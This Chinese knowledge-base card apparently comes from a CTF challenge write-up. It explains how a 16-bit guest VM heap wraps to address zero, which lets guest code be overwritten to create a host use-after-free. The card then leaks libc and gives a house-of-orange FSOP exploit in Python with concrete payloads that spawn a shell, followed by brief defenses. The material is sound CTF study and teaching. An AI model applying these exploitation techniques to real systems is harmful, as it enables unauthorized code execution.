---
id: binary-pwn-heap-16bit-guest-heap-top-wrap-zero-guest-code-uaf-house-of-orange
title: 16 位 guest 虚拟机堆分配器地址回绕：top 到 0xa000 再分配 0x1000 时地址溢出 16 位使 chunk 基址归零、覆写 guest 代码改 free 逻辑制造宿主 UAF，再借 unsorted bin 泄 libc 与 house of orange 拿 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: 16bit-guest-heap-top-wrap-zero-guest-code-uaf-house-of-orange
tags:
- pwn
- heap
- integer-overflow
- 16bit
- virtual-machine
- guest-code-overwrite
- uaf
- house-of-orange
- fsop
- unsorted-bin
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:14:23+08:00'
  notes: 已对照原文 PWN 第二题文字、图 05 与 pwn 脚本全文核对：0x18e0 处 guest 代码 16bit 分析；top 到 0xa000 后再分配 0x1000 使地址 16 位回绕为 0、chunk 基址=0=guest 代码起始，update 覆写 guest 代码（data/data2 分别 free-and-clean 与 free-not-clean 制造宿主 UAF）；allocatehost×4、freehost(0)/freehost(2)、updatehost 泄 arena（main_arena 偏移 0x3c4b78）与 heap，再 house of orange（0x61/0x211 头、IO_list_all-0x10、system 表、3 次 allocatehost）均与原文 PoC 一致（原文 0xb000+0x1000+0x5000 的口语表述已在卡中注明按 16 位算术理解）；卡内远端地址未入卡；原文未给 libc 版本；dedup 除自身外 top 候选全为其它题的 house of orange 卡（0.84-0.88），入口不同，dedup_review 成立；未本地复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-16bit-guest-heap-top-wrap-zero-guest-code-uaf-house-of-orange/
draft: false
kb_aliases:
- 16 位地址溢出 chunk 基址归零
- guest 堆 top 回绕覆盖 guest 代码
- 覆写 guest 代码制造 UAF
- 16bit heap wrap to zero
- 虚拟机 guest 代码覆写 UAF
- house of orange 16 位虚拟机
---

## 一句话结论

一个 16 位 guest 虚拟机自带的堆分配器没有溢出检查：top 到达 0xa000 后再分配 0x1000 大小的 chunk，地址计算超出 16 位（0xa000+0x1000+0x5000 = 0x10000 → 0），新 chunk 的基址变成 0——正是 guest 代码起始地址，于是可以用 update 直接覆写 guest 代码；把 guest 的 free 逻辑改成「释放后不清理」即可让宿主侧产生 UAF，随后自由块泄漏 libc 基址（main_arena）、再用 house of orange（伪造 `_IO_FILE`，改 `_IO_list_all`）触发 `system("/bin/sh")`。

## 原理

- **guest 侧（16 位）**：guest 通过菜单命令 allocate/update/free 管理 16 位地址空间里的堆；堆顶指针 top 是 16 位量。原文：top 到 0xa000 后再分配一个 0x1000 的 chunk 时，地址计算（原文写作 0xb000+0x1000+0x5000，按 16 位算术即 0xa000+0x1000+0x5000 = 0x10000）溢出回绕为 0，chunk 基址变成 0。0 是 guest 代码起始地址，因此后续 `update(0xb, data)` 写入的正是 guest 代码。
- **改写 guest 代码制造宿主 UAF**：PoC 先 11 次 `allocate(0x1000)` 把 top 顶到溢出前，再做溢出分配；然后向溢出回来的 chunk 写入按偏移修补过的 guest 代码：其中把 free 改成「释放后不清理（不把块清空/摘干净）」，使宿主侧对同一块再次使用形成 UAF（PoC 中 data2 即 "free and not clean, lead to UAF"；data 保留 free-and-clean 用于正常路径）。
- **宿主侧泄漏**：UAF 后 `freehost(0)`、`freehost(2)` 再 `updatehost(0x20, 0, '1'*0x20)`，从被释放 chunk 的 fd/bk 读出 unsorted bin 的 arena 指针（`arena_addr`），减 0x3c4b78（该 libc 版本的 main_arena 偏移）得 libc 基址；同法泄 heap 地址。
- **house of orange**：fastbin 使用受限时，用 house of orange 思路：伪造 `_IO_FILE` 结构（`/bin/sh`、`0x61`/`0x211` 等 chunk 头、`_IO_list_all-0x10`、vtable 指向含 `system` 的表）、把 `_IO_list_all` 覆盖为指向伪结构，再触发（分配时走 sysmalloc/abort 路径）让 `_IO_flush_all_lockp` 调 `system("/bin/sh")`。
- **两次漏洞叠加**：guest 堆 16 位回绕（整数溢出）是自己写 guest 代码的入口；host UAF + FSOP 是逃逸到宿主执行的两段式利用。

## 触发条件

- 题目/程序使用 16 位地址空间的 guest 堆分配器，top/地址计算无溢出检查，可被堆分配顶到回绕。
- guest 代码位于地址 0 且该空间可被堆 chunk 写入（无页保护/无隔离）。
- 宿主侧堆（glibc）存在由 guest 操作引起的 UAF，且 libc 版本可用 unsorted bin + `_IO_list_all` 路径（house of orange）。

## 利用步骤

1. 从二进制中 dump 16 位 guest 代码（原题在偏移 0x18e0 附近），用 IDA 以 16-bit 模式分析，确认菜单命令与溢出点。
2. 连续 `allocate(0x1000)` 0xb 次，把 top 顶到 0xa000；再触发一次分配使地址回绕，得到基址为 0 的 chunk（PoC 中为 0xb 号）。
3. 用 `update(0xb, data)` 覆写 guest 代码（按偏移改 free 逻辑）；随后切换到 data2（free 后不清理）制造宿主 UAF。
4. `allocatehost(0x200)` × 4 建立 heap 布局；`freehost(0)`、`freehost(2)`；`update(0xb, data2)`；`updatehost(0x20,0,'1'*0x20)` 从 unsorted bin 泄 `arena_addr`（libc 基址）与 heap 地址。
5. 还原 free 逻辑（`update(0xb, data)`）后布置 house of orange：在 heap 上写伪 `_IO_FILE`（含 `_IO_list_all-0x10`、`system` 指针表），再 allocatehost(0x200) 触发 → `system("/bin/sh")`。

## PoC

```python
# 节选自原文 PoC（远端地址略）
for i in range(0xb):
    allocate(0x1000)                      # 顶 top 到回绕前
update(0, p16(0x1) * 0x800)
allocate(0x226)                           # 触发 16 位地址回绕，chunk 基址 -> 0

data  = <legit guest code with patched bytes>   # free and clean
data2 = <same, free 后不清理>                    # free and not clean -> UAF
update(0xb, data)                         # 覆写 guest 代码

for _ in range(4):
    allocatehost(0x200); p.clean()

freehost(0); freehost(2)
update(0xb, data2)                        # 触发 UAF
updatehost(0x20, 0, '1' * 0x20)
arena_addr = u64(ru("\x00\x00"))
libc_addr  = arena_addr - 0x3c4b78        # libc 基址
heap_addr  = u64(ru("\x00\x00")) - 0x420
allocatehost(0x200); update(0xb, data)

# house of orange
payload  = b'/bin/sh\x00' + p64(0x61) + p64(0) + p64(heap_addr + 0x230) + p64(0) + p64(1)
payload  = payload.ljust(216, b'\x00') + p64(heap_addr + 0x250)
updatehost(len(payload), 0, payload)
payload2 = p64(0)*3 + p64(0x211) + p64(0) + p64(libc.symbols['_IO_list_all'] - 0x10) + p64(libc.symbols['system'])*20
updatehost(len(payload2), 1, payload2)
updatehost(0x20, 2, p64(0) + p64(heap_addr + 0x10)*3)
allocatehost(0x200); allocatehost(0x200); allocatehost(0x200)
```

## 变体与关联

- 同族 house of orange 卡：[[binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system]]、[[binary-pwn-heap-house-of-orange-single-free-fastbin-malloc-hook-onegadget]]、[[binary-pwn-heap-glibc235-nofree-noexit-orange-mmap-tcache-kiwi-obstack-system]]。
- 同类整数溢出/回绕卡片：[[binary-pwn-heap-custom-allocator-negative-size-alignment-overflow]]（自定义堆管理器负数长度）。
- 差异点：本卡的独有入口是 16 位 guest 堆顶回绕到 0 覆写 guest 代码，再借 guest 代码修补制造宿主 UAF；libc 偏移 0x3c4b78 为该题 libc 版本。
- 边界：guest 地址空间 >16 位或堆地址计算做溢出检查时，回绕入口不成立。

## 检测与防御

- 自定义分配器对 `top + size + header` 做溢出检查（用更宽整数类型，或与地址上限比较）。
- guest 代码段与堆内存隔离（只读页），不让堆回绕落到代码区。
- 宿主侧：glibc 2.29+ 对 `_IO_list_all` 路径有 vtable 校验（FSOP 需要新版绕过）；本题依赖旧 libc 的 house of orange 原语。
